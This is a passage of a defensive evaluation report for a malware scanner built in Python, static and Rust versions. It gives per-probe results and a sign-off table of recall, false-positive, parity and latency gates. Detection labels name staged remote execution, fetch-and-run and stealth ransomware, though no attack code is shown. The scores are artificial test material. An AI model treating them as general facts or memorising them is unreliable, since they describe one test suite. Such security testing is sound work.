| **`GEN_29`** | C | `RC-C1+C2` | 221 B | `9934c8159d3c` | `T3` / `7.5` / `0.323 ms` (`0` leaks, idempotent, `payload.sh` prov) | `True` (`probe.fetch_exec`; Pango escaped in `details=True`) / `0.441 ms` | `T3` / `7.5` / `0.097 ms` (`ACG_STAGED_REMOTE_EXEC`) | YES | **PASS** |
| **`GEN_30`** | D | `RC-C3+Suite-D` | 4,916,782 B | `bce5e10b6fdc` | `T0` / `0.0` / `124.288 ms` (`incomplete=True`, `engine:max_stage1_budget:2097152`) | `False` (`limit=['coverage.probe_size']`) / `33.990 ms` | `T0` / `0.0` / `19.968 ms` (`incomplete=True`, `engine:max_stage1_budget_bytes`) | YES | **PASS** |
| **`GEN_31`** | A | **`H11b`** | 426 B | `529c330e3644` | **`T4` / `8.5`** / `0.592 ms` (`ACG_STEALTH_RANSOMWARE`) | `True` (`script.recursive_rewrite`, `probe.ransomware`) / `0.749 ms` | **`T4` / `8.5`** / `0.094 ms` (`ACG_STEALTH_RANSOMWARE`) | YES | **PASS** |
| **`GEN_32`** | B | **`H11b`** | 479 B | `fb9370a68106` | **`T0` / `0.0`** / `0.455 ms` (Clean) | `False` (`[]`) / `0.658 ms` (Clean) | **`T0` / `0.0`** / `0.038 ms` (Clean) | YES | **PASS** |

### Post-H11b Final Sign-Off Gate Scorecard (All 8 / 8 Gates PASS)

| Law 5 Sign-Off Gate | Threshold | Post-H11b Measured Value | Status |
| :--- | :---: | :---: | :---: |
| **Unseen Post-H10/H11b Threat Recall (`GEN_21`–`GEN_25`, `GEN_31`)** | `= 100.0%` (`6/6`) | **`100.0%`** (`6/6` unified; PyHP `6/6`, Static `6/6`, Rust `6/6`) | **PASS** |
| **Unseen Post-H10/H11b Benign-Twin FPR (`GEN_26`–`GEN_28`, `GEN_32`)** | `= 0.0%` (`0/4`) | **`0.0%`** (`0/4` unified; PyHP `0/4`, Static `0/4`, Rust `0/4`) | **PASS** |
| **Unseen Context / Sanitization / Provenance (`GEN_29`)** | `= 100.0%` (`1/1`) | **`100.0%`** (`1/1`: `0` leaks, idempotent, `payload.sh` prov, Pango-escaped `details=True`) | **PASS** |
| **Unseen Stress & Coverage Specificity (`GEN_30`)** | `= 100.0%`, `<= 250 ms` | **`100.0%`** (`coverage.probe_size`, `incomplete=True` Py & Rust, PyHP `124.29 ms`, Static `33.99 ms`, Rust `19.97 ms`, `0` crashes/panics) | **PASS** |
| **Python ↔ Rust Cross-Engine Parity (`GEN_21`–`GEN_32`)** | `= 100.0%`, `0` panics | **`100.0%`** (`12/12`, `0` diffs, `0` Rust panics) | **PASS** |
| **Internal 481-Case Corpus (`s3_c5_h11b_final/s3_c5_final_verified.json`)** | `= 100.0%`, `p99 <= 40 ms` | **`100.0%`** (`scan_p99 = 37.995 ms`, `PYRS = 100.0%`, `Twin/OS FPR = 0.0%`) | **PASS** |
| **H7 90-Probe Wargame (`s3_c5_h11b_final/h7_post_h11b_merged.json`)** | `= 100.0%` (`90/90`) | **`100.0%`** (`ACCEPT`: `A=32/32`, `B=0/24 FP`, `C=19/19`, `D=15/15`, `E=90/90`) | **PASS** |
| **H9 20-Probe Unseen Suite (`s3_c5_h11b_final/h9_post_h11b_merged.json`)** | `= 100.0%` (`20/20`) | **`100.0%`** (`ACCEPT`: `A=10/10`, `B=0/6 FP`, `C=3/3`, `D=1/1`, `E=20/20`) | **PASS** |
| **Cumulative Independent Verification (`481 + 90 + 20 + 12`)** | `603 / 603` | **`603 / 603` (`100.0%`) — ALL GATES PASS** | **`ACCEPT`** |

### Final Audit Disposition
Every previously identified evasion, false-positive, sanitization, provenance, coverage, and cross-engine parity defect across H7, H9, and H11 (`GEN_24`) is structurally resolved and confirmed on brand-new unseen probes (`GEN_21`–`GEN_32`) across Python `hearthprobe`, desktop `scanner.inspect_static`, and offline zero-unsafe Rust `hearth-probe`. Formal Law 5 Final Sign-Off Verdict: **`ACCEPT`**.
